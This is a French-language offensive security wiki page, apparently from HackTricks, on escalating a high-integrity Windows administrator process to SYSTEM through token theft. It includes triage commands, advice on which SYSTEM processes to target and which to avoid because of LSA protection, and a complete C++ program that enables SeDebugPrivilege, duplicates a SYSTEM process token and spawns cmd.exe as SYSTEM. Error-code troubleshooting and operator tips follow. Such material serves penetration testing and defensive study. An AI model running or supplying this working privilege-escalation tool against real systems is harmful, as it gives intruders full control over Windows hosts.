# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>De SeImpersonate à SYSTEM

{{#include ../../banners/hacktricks-training.md}}

Cette page porte sur la version **manuelle** du passage d’un **processus administrateur à intégrité élevée** à **`NT AUTHORITY\SYSTEM`** , en **ouvrant un processus SYSTEM non protégé, en dupliquant son jeton et en lançant un processus enfant avec ce jeton**.

Si vous disposez uniquement de **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** , mais que vous **ne pouvez pas ouvrir un processus SYSTEM adapté**, la méthode **Potato / canal nommé** est généralement plus fiable :

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Si votre objectif n’est pas seulement d’obtenir `SYSTEM`, mais un **jeton SYSTEM doté d’autant de privilèges que possible**, consultez également :

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Triage rapide

Avant d’essayer de dérober un jeton, vérifiez rapidement le contexte :

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Remarques pratiques :

- Un jeton administrateur à **intégrité élevée** suffit généralement à **activer `SeDebugPrivilege`** et à ouvrir de nombreux processus SYSTEM non protégés.
- **`CreateProcessWithTokenW` nécessite `SeImpersonatePrivilege`** pour l’appelant. Si cette API échoue avec l’erreur `1314`, utilisez `CreateProcessAsUserW` après avoir déjà dupliqué un jeton principal SYSTEM.
- Sur les versions modernes de Windows, **`lsass.exe` est souvent une mauvaise cible** , car **la protection LSA / PPL** bloque l’accès, même pour les administrateurs disposant de `SeDebugPrivilege`. Privilégiez **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** ou un processus **`svchost.exe`** précoce exécuté sous SYSTEM.
- Tous les processus SYSTEM ne possèdent pas un jeton aussi utile. Si vous obtenez SYSTEM, mais constatez qu’il manque des privilèges, essayez un autre processus SYSTEM au lieu de conclure que la technique ne fonctionne pas.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Choisir le PID avec soin

Le moyen le plus simple de faire fonctionner cette méthode de manière fiable consiste à **choisir un processus SYSTEM dont la DACL autorise effectivement les Administrateurs à interroger le processus et à dupliquer son jeton**.

Bons candidats à tester en premier :

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- certaines instances précoces de `svchost.exe` exécutées sous SYSTEM

À éviter par défaut :

- `lsass.exe` sur les hôtes où **RunAsPPL / la protection LSA** est activée
- les processus protégés ou sensibles du point de vue de la sécurité qui renvoient `Access denied`, même après l’activation de `SeDebugPrivilege`

Vous pouvez examiner les processus candidats, ainsi que leurs jetons et leurs ACL, à l’aide de **Process Explorer** ou de **Process Hacker** en mode élevé.

### Code

Le code suivant est tiré de [cet article sur les jetons d’accès](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Il accepte un **identifiant de processus en argument** et démarre un shell de commandes **sous l’identité de l’utilisateur** de ce processus.<sup>[[3]](#references)</sup>\
Depuis un processus à intégrité élevée, vous pouvez **indiquer le PID d’un processus exécuté sous le compte System** (comme `winlogon` ou `wininit`) et lancer un `cmd.exe` en tant que SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Notes utiles sur les API et les droits d’accès

L’exemple utilise `MAXIMUM_ALLOWED`, mais pour les opérations réelles, il est utile de garder à l’esprit les droits minimaux nécessaires :

- `OpenProcessToken()` exige uniquement que le **handle du processus** ait été ouvert avec **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Pour utiliser `CreateProcessWithTokenW()`, le **handle du jeton principal** doit disposer des droits **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` doit créer un **jeton principal** (`TokenPrimary`), et pas seulement un jeton d’emprunt d’identité.
- Si vous avez déjà emprunté l’identité de SYSTEM et que `CreateProcessWithTokenW()` échoue encore avec `1314`, essayez plutôt `CreateProcessAsUserW()`.

Cela signifie qu’**ouvrir le processus cible avec `PROCESS_ALL_ACCESS` est généralement inutile et plus bruyant** que de demander uniquement les droits nécessaires pour interroger le jeton.

## <span class="translation-source-anchor" id="error"></span>Erreur

Il peut arriver que vous essayiez d’emprunter l’identité de System sans succès et obteniez une sortie semblable à celle-ci :

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Cela signifie que même si vous vous exécutez avec un niveau d’intégrité élevé, **vous n’avez pas suffisamment d’autorisations** sur ce processus ou ce jeton cible.\
Vérifions les autorisations actuelles de l’administrateur sur les processus `svchost.exe` avec **Process Explorer** (vous pouvez aussi utiliser **Process Hacker**) :

1. Sélectionnez un processus `svchost.exe`
2. Clic droit --> Propriétés
3. Dans l’onglet « Sécurité », cliquez sur le bouton « Autorisations » en bas à droite
4. Cliquez sur « Avancé »
5. Sélectionnez « Administrateurs » et cliquez sur « Modifier »
6. Cliquez sur « Afficher les autorisations avancées »

![Code - Erreur : 6. Cliquez sur « Afficher les autorisations avancées »](<../../images/image (437).png>)

L’image précédente présente tous les privilèges dont dispose le groupe « Administrateurs » sur le processus sélectionné (comme vous pouvez le voir pour `svchost.exe`, il ne dispose que des privilèges « Interroger »).

Examinons les privilèges dont dispose le groupe « Administrateurs » sur `winlogon.exe` :

![Code - Erreur : examinez les privilèges dont dispose le groupe « Administrateurs » sur winlogon.exe](<../../images/image (1102).png>)

Dans ce processus, le groupe « Administrateurs » peut « Lire la mémoire » et « Lire les autorisations », ce qui permet probablement aux administrateurs d’emprunter le jeton utilisé par ce processus.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Causes courantes d’échec

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`** : la DACL du processus vous bloque ou la cible est **protégée/PPL**. Choisissez un autre processus SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`** : le handle de votre jeton a été ouvert sans les droits suffisants, ou la DACL du jeton cible empêche sa duplication.
- **`CreateProcessWithTokenW()` -> `1314`** : l’appelant n’a pas actuellement **`SeImpersonatePrivilege`** activé. Essayez d’abord de l’activer ou utilisez `CreateProcessAsUserW()` avec le jeton principal dupliqué.
- **`CreateProcessWithTokenW()` -> `1326`** après des échecs précédents : cela signifie souvent simplement que l’étape précédente de duplication du jeton ou d’usurpation d’identité a échoué ; il n’y a donc aucun jeton principal utilisable pour lancer le processus enfant.

## <span class="translation-source-anchor" id="operator-notes"></span>Notes à l’intention de l’opérateur

- Cette technique est très pratique lorsque vous disposez déjà des privilèges **d’administrateur local et d’intégrité élevée** et souhaitez simplement accéder rapidement et manuellement à SYSTEM, sans démarrer un service ni mettre en place une chaîne de coercition via un canal nommé.
- Dans les environnements Windows 11 / Server renforcés, **la protection LSA est de plus en plus courante** ; un flux de travail qui suppose que `lsass.exe` est toujours lisible est donc fragile. **`winlogon.exe` / `wininit.exe` / `services.exe` sont généralement de meilleurs premiers choix**.<sup>[[2]](#references)</sup>
- Si vous vous retrouvez dans le contexte d’un **compte de service** plutôt que sur un bureau d’administrateur avec élévation de privilèges, la **famille Potato** est généralement mieux adaptée que cette page.



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Microsoft : CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost : Exploiter les jetons Windows pour compromettre Active Directory sans toucher à LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Comprendre et exploiter les jetons de processus — Partie II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
